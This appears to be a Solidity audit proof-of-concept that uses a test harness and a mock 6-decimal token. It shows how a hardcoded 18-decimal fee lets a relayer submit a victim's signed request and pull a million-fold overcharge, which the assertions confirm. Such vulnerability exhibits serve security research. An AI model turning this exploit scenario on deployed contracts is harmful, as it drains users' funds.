// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract SixDecToken_9113_L07b2_r3 {
    mapping(address => uint256) private _balances;
    mapping(address => mapping(address => uint256)) private _allowances;
    uint256 private _totalSupply;

    function decimals() public pure returns (uint8) { return 6; }
    function mint(address to, uint256 amount) public { _balances[to] += amount; _totalSupply += amount; }
    function balanceOf(address a) public view returns (uint256) { return _balances[a]; }
    function allowance(address o, address s) public view returns (uint256) { return _allowances[o][s]; }
    function approve(address s, uint256 a) public returns (bool) { _allowances[msg.sender][s] = a; return true; }
    function transfer(address r, uint256 a) public returns (bool) {
        require(_balances[msg.sender] >= a, "bal");
        _balances[msg.sender] -= a; _balances[r] += a; return true;
    }
    function transferFrom(address f, address t, uint256 a) public returns (bool) {
        require(_balances[f] >= a, "bal");
        require(_allowances[f][msg.sender] >= a, "allow");
        _balances[f] -= a; _balances[t] += a; _allowances[f][msg.sender] -= a;
        return true;
    }
}

contract Exploit_9113_L07b2_r3 is ExhibitHarness {
    uint256 constant PK = 0xA11CE;
    address constant RELAYER = address(0xB0B);

    function exploit() internal override {
        address victim = vm.addr(PK);
        SixDecToken_9113_L07b2_r3 usdc = new SixDecToken_9113_L07b2_r3();

        _victim(victim);
        _attacker(RELAYER);
        _protocol(address(blueprint));
        _measureToken(address(usdc));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        // Owner registers a 6-decimal token and sets cost to 1e18, intending a 1-token fee
        // under the hardcoded 18-decimal convention.
        blueprint.addPaymentAddress(address(usdc));
        blueprint.setCreateAgentTokenCost(address(usdc), 1e18);

        // Victim holds enough base units to cover the erroneous 1e18 charge (1e12 tokens).
        usdc.mint(victim, 2e18);
        vm.prank(victim);
        usdc.approve(address(blueprint), 2e18);

        bytes32 pid = bytes32(uint256(0x1234));
        string memory proposal = "proposal";
        string memory url = "https://app.crestal.network";
        bytes memory sig = _sign(pid, proposal, url);

        // Relayer submits the victim's signed request; contract pulls 1e18 base units
        // (1e12 tokens) instead of the intended 1e6 base units (1 token).
        vm.prank(RELAYER);
        blueprint.createAgentWithTokenWithSig(pid, proposal, address(0), url, address(usdc), sig);

        assertEq(usdc.balanceOf(victim), 1e18, "victim overcharged 1e12x");
        assertEq(usdc.balanceOf(blueprint.feeCollectionWalletAddress()), 1e18, "fee collected");
        assertGt(1e18, 1e6, "overcharge factor");
    }

    function _sign(bytes32 pid, string memory proposal, string memory url) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
